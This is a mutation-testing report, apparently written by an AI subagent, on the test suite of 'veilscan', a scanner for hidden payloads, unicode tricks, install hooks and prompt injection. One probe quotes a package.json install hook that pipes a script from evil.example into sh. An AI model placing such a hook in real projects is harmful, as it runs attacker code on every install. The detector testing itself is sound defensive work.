# R7 — Mutation Testing Report (veilscan)

> **状态：已完稿**
> 实验工件：`veilscan/.openclaw/tmp/r7/`（results.json / mutate.py / probe_survivors.py / 突变副本 / pristine 副本）
> 日期：2026-11-09 · 执行：R7R2 subagent（实验由前任跑完，本任完成分析与报告）

## 0. 摘要

- 基线：**146 passed**（BASE rc=0，未突变副本）
- 突变体：**26** · killed **21** · survived **5**（M01、M02、M09、M13、M26）
- 杀出率：**21/26 = 80.8%**
- 5 个幸存者经探针验证：**0 等价突变、2 近等价/极窄可达（M01、M09）、3 真实测试缺口（M02、M13、M26）**
- 总评：**PASS-WITH-FIXES**（详见 §5）

## 1. 方法

1. `mutate.py` 定义 26 个突变体（单点改动：常量、谓词取反、正则弱化、字段映射错位、排序替换等），每次从 `pristine/src` 恢复后只施加一个突变到工作副本，跑全量 `pytest -q`（146 用例）。
2. 判定：任一测试变红（FAILED/ERROR）或 rc≠0 即 **killed**；全绿即 **survived**。
3. BASE 对照：未突变副本 146 passed，确认测试套件本身健康、突变结果可信。
4. 幸存者用 `probe_survivors.py`（及续作 probe）构造对抗输入，比对 pristine vs 突变语义（运行时常量/正则补丁，语义与文件突变一致），判定"真实缺口"还是"等价突变"。

## 2. Mutant 对照表（26 行）

| # | 模块 | 位置/目标 | 突变内容 | Killed? | 击杀测试（failed tests） |
|---|------|-----------|----------|:------:|--------------------------|
| M01 | hidden_media | `hidden_media.py` EDGE_RATIO_MIN | 0.02 → 0.5（edge 门大幅收紧） | ❌ 存活 | — |
| M02 | hidden_media | `hidden_media.py` ALPHA_STD_MIN | 12.0 → 2.0（alpha 方差下限放宽） | ❌ 存活 | — |
| M03 | hidden_media | `hidden_media.py` INK_PIXELS_MIN | 50 → 50000（ink 下限实质关闭） | ✅ | golden_findings；hidden_text_png / sparse_small_text alpha 用例；rule_contract_shapes（4） |
| M04 | hidden_media | `hidden_media.py` `structured` 谓词 | 整体取反 | ✅ | 上述 4 项 + uniform_rgb_smooth_alpha_fade_zero_hits（5） |
| M05 | hidden_media | `hidden_media.py` `significant` 谓词 | 整体取反 | ✅ | 同 M03 的 4 项（4） |
| M06 | hidden_media | `hidden_media.py` LSB smooth 门 | `if smooth > LSB_SMOOTH_MAX` 短路禁用（三门之一） | ✅ | clean_rgba_gradient_noise_zero_hits；lsb_not_flagged_on_noise_image（2） |
| M07 | unicode_tricks | `unicode_tricks.py` 探测器注册表 | tag_payload 探测器移除 | ✅ | golden_findings；mal_tag.md 样例；all_six_sub_rules_fire；tag_payload_decoded_into_snippet（4） |
| M08 | unicode_tricks | `unicode_tricks.py` tag 解码偏移 | `0xE0000` → `0xE0020`（解码失效） | ✅ | 同 M07 的 4 项（4） |
| M09 | unicode_tricks | `unicode_tricks.py` `_BIDI_FMT/_BIDI_NAMES` | LRM/RLM/ALM 不再被排除（FP 方向） | ❌ 存活 | — |
| M10 | unicode_tricks | `unicode_tricks.py` zero-width ASCII 主导门 | 置 `if False:`（emoji ZWJ 等将误报） | ✅ | benign_arabic.md / benign_emoji.md 零命中（2） |
| M11 | install_hooks | `install_hooks.py` pipe_to_shell 正则 | 去掉 `\|` 锚（无管道的 curl…sh 也命中） | ✅ | golden_findings；sample_rule_id_and_line[pipe_to_shell]（2） |
| M12 | install_hooks | `install_hooks.py` discussed_context 降级 | 降级逻辑短路（文档引用保持满严重度） | ✅ | readme / skill_md backtick discussion 降级 2 用例（2） |
| M13 | install_hooks | `install_hooks.py` HOOK_RE | 字段名 typo：`install` → `instal`（裸 install 钩子漏报） | ❌ 存活 | — |
| M14 | injection_text | `injection_text.py` 短语表 | 删 2 条高信号短语（you_are_now、zh_forget_previous） | ✅ | golden_findings；mal_injection_en.md；blog 引用降级×2、blog 仅 info（4） |
| M15 | injection_text | `injection_text.py` quoted 降级 | `if m.quoted:` 短路（引用短语按 HIGH 评） | ✅ | golden_findings；blog 引用降级×5；blog 仅 info（7） |
| M16 | injection_text | `injection_text.py` `_MEDIUM_WINDOW_LINES` | 2 → 0（组合窗口 3 行 → 1 行） | ✅ | golden_findings；medium 样例×2；combo 元数据×2（5） |
| M17 | exfil_probe | `exfil_probe.py` combo 条件 | AND → OR（单边也报 combo） | ✅ | combo 指向首动作；benign×2 零命中；single_side_not_reported×2（5） |
| M18 | entropy_blob | `entropy_blob.py` 熵门 | 4.5/3.5 → 2.0（低熵串放行） | ✅ | benign_hash_listing.txt 零命中（1） |
| M19 | entropy_blob | `entropy_blob.py` MAX_DECODE_DEPTH | 2 → 1（双重编码载荷漏报） | ✅ | golden_findings；mal_blob_nested.md；depth_two 用例（3） |
| M20 | sarif | `report/sarif.py` level 映射 | `high` → `warning` | ✅ | test_level_mapping_all_severities（1） |
| M21 | sarif | `report/sarif.py` SARIF_VERSION | 2.1.0 → 2.2.0 | ✅ | cli_sarif_smoke；schema_and_version；empty_result；dispatch（4） |
| M22 | json_out | `report/json_out.py` SCHEMA_VERSION | "1" → "2" | ✅ | test_cli_scan_smoke；cli_json_format_smoke（2） |
| M23 | json_out | `report/json_out.py` 字段映射 | `files_scanned` ← `files_skipped` | ✅ | test_cli_scan_smoke（1） |
| M24 | engine | `engine.py` exclude 列表 | 去掉 `node_modules` | ✅ | test_engine_skips_excluded_dirs（1） |
| M25 | engine | `engine.py` DEFAULT_MAX_BYTES | 2MiB → 0（全部截成空） | ✅ | 全套大面积连坐，79 项（79） |
| M26 | engine | `engine.py` 末尾排序 | `sort(key=sort_key)` → `reverse()` | ❌ 存活 | — |

## 3. 幸存者分析（M01/M02/M09/M13/M26）

探针：`.openclaw/tmp/r7/probe_survivors.py`（已补完，5 条全部证实行为翻转，0 条等价突变）。方法：构造对抗输入，运行时常量/正则补丁模拟突变（语义与文件突变一致），比对 pristine vs mutant 判定。

### M01 — EDGE_RATIO_MIN 0.02→0.5：近等价（极窄可达，FP/FN 边界）

- **探针**：64×64 均匀 RGB PNG，56×56 不透明 alpha 方块（`stats: alpha_edge=0.057, conc=0.070, diff_edge=0.059`）。
- **结果**：pristine → `hidden_media.alpha_layer`；M01 → 无发现。**判定翻转，非等价**。
- **分析**：翻转仅发生在"结构化但非文本状"的色块类内容（edge 比 ∈[0.02,0.5) 且 ink-edge 集中度<0.15）。真实隐文的边缘集中在字形上（conc≥0.15），走第一个析取项，不受此常量影响——所以 M01 实际只漏掉"色块型"alpha 隐藏内容，影响面窄。
- **建议补测**：加边界用例（上述 alpha 方块图）并断言命中，钉住 EDGE_RATIO_MIN 的边界语义；或者在 T3 文档明确"alpha_layer 只针对文本状结构"并把方块归为接受的漏报，再加反向钉住测试（两种取一，但必须钉住）。

### M02 — ALPHA_STD_MIN 12.0→2.0：真实缺口（阈值边界未钉）

- **探针**：300×300 均匀 RGB PNG，3×60 淡 1px 笔划（`alpha_std=11.39, diff_std=11.39`，恰好落在 [2,12) 且 <DIFF_STD_MIN=20）。
- **结果**：pristine → 无发现；M02 → `hidden_media.alpha_layer`。**判定翻转，非等价**。
- **分析**：这正是常量注释自认的"sparse small text is low-std"盲区。现有 `test_sparse_small_text_alpha_hits_alpha_layer` 走的是 diff_std≥20 通道，没钉住 alpha_std∈[2,12) ∧ diff_std<20 这条边界。M02 是 FP 方向（多报），但反过来说明当前代码对该区间"漏报"与否没有任何测试锁定——产品行为全靠常量值默默决定。
- **建议补测**：用上述淡笔划图加用例，并**先定策略**：若淡隐文应报 → 当前阈值是产品 bug，修阈值+测；若不应报 → 断言"不报"（该用例即可杀死 M02）。

### M09 — LRM/RLM/ALM 不再排除：近等价（可达面极窄，FP 方向）

- **探针**：一行里同时含 U+200B（zero-width，被 `_WATCH_RE` 看守）和代码 token 内的 U+200E。
- **结果**：pristine → 仅 `unicode_tricks.zero_width`；M09 → **多报** `unicode_tricks.bidi_override`。**判定翻转，非等价**。
- **分析**：模块文档明确"LRM/RLM/ALM 是 marks 不是 overrides，故意不报"，但这个负面契约没有任何测试钉住。且 `_WATCH_RE` 快路径让"纯 LRM 行"永远进不了检测器，突变只能在"混合行"触发——即等价性被另一个常量意外保护，不是被测试保护。风险：未来有人扩大 `_WATCH_RE` 或重构快路径，M09 类 FP 就会裸奔。
- **建议补测**：负面契约用例：混合行（zero-width + 代码 token 内 LRM）断言**只**出 zero_width、不出 bidi_override（可杀死 M09）；再加纯 LRM 行断言零发现。

### M13 — HOOK_RE `install`→`instal`：真实缺口（样例覆盖不全）

- **探针**：package.json 含裸 `"install": "curl http://evil.example/x.sh | sh"`。
- **结果**：pristine → `manifest_install_hook` + `pipe_to_shell`；M13 → **漏报** `manifest_install_hook`（pipe_to_shell 是另一条正则碰巧撈回，不算覆盖）。**判定翻转，非等价**。
- **分析**：`test_sample_rule_id_and_line[manifest_*]` 样例只覆盖 preinstall/postinstall/prepare 等变体，裸 `install` 钩子恰好没人测——而 npm 生态里 `install` 是最常见、最危险的钩子之一。这是五条里**最值得优先修**的缺口。
- **建议补测**：package.json fixture 加 `"install"` 钩子用例，断言 `install_hooks.manifest_install_hook` 的 rule_id+行号（顺手把 5 个钩子字段全参数化覆盖）。

### M26 — sort→reverse：真实缺口（输出顺序契约未钉）

- **探针**：单文件同时触发 `injection_text.high_signal_phrase`(HIGH) 与 `unicode_tricks.zero_width`(MEDIUM)；插序 [HIGH, MEDIUM]（规则按 meta.id 字母序注册）。
- **结果**：pristine 输出按 sort_key（严重度降序）→ [HIGH, MEDIUM]；M26 → [MEDIUM, HIGH]。**输出顺序翻转，非等价**。
- **分析**：`sort_key()`（severity 降序 → path → line → rule_id）显然是刻意的输出契约，但 146 条用例没一条断言完整顺序（golden 只比集合/单条），`reverse()` 混过去。注意：由于规则注册是字母序、reverse 恰好在很多场景与排序巧合一致，突变能存活一半是运气；一旦新增规则或改注册序，输出顺序就会悄悄漂移，下游 SARIF/golden 消费者可能连坐。
- **建议补测**：多发现场景断言 findings 的**完整有序列表**（rule_id+severity 序列），直接钉住排序契约。

## 4. 杀出率统计

| 指标 | 值 |
|------|----|
| 突变体总数 | 26 |
| Killed | 21 |
| Survived | 5（M01、M02、M09、M13、M26） |
| **杀出率** | **21/26 = 80.8%** |
| 等价突变（探针证实） | 0（M09 近等价，见 §3） |
| 调整后杀出率（剔除近等价 M01/M09） | 21/24 = 87.5% |

按模块：hidden_media 4/6、unicode_tricks 3/4、install_hooks 2/3、injection_text 3/3、exfil_probe 1/1、entropy_blob 2/2、sarif 2/2、json_out 2/2、engine 2/3。

击杀质量观察：多数突变被**专门的规则单测 + e2e golden 双重**击杀（如 M03/M04/M05/M07/M08），说明关键路径有冗余覆盖，很好；M18/M20/M23/M24 各仅 1 条测试击杀，属单点覆盖，但这些点本身语义明确，风险可接受。M25 的 79 连坐是"全文件截断"型粗突变，参考价值有限。

## 5. 总评：**PASS-WITH-FIXES**

**理由**：

- 杀出率 80.8%（剔除近等价后 87.5%），核心检测逻辑（各规则谓词、正则、解码、映射、排除表）被杀得干净且常有"单测+e2e golden"双保险；测试套件整体质量良好，无 REJECT 级问题。
- 5 个幸存者全部被探针证实**非等价**：3 个真实测试缺口（M02 阈值边界、M13 裸 install 钩子、M26 排序契约），2 个近等价窄可达（M01 色块边界、M09 LRM 负面契约）。全部可用 4–5 条针对性测试钉住，成本低。

**FIXES（按优先级）**：

1. **P1** M13：package.json 裸 `install` 钩子用例（安全产品漏报最常见钩子，优先）。
2. **P1** M09：LRM/RLM/ALM 负面契约测试（防未来快路径重构裸奔 FP）。
3. **P2** M26：findings 完整有序断言（钉住输出契约）。
4. **P2** M02：alpha_std∈[2,12)∧diff_std<20 边界用例（同时明确产品策略）。
5. **P3** M01：alpha 色块边界用例或文档化为接受的漏报（二选一钉住）。

**过程备注**：本报告由 R7R2 子代理完成（前任两次因网关故障中断）；26 突变实验沿用 `results.json`（未重跑），幸存者探针为本任补完并全部验证。工件保留于 `veilscan/.openclaw/tmp/r7/`，真项目只读未动。
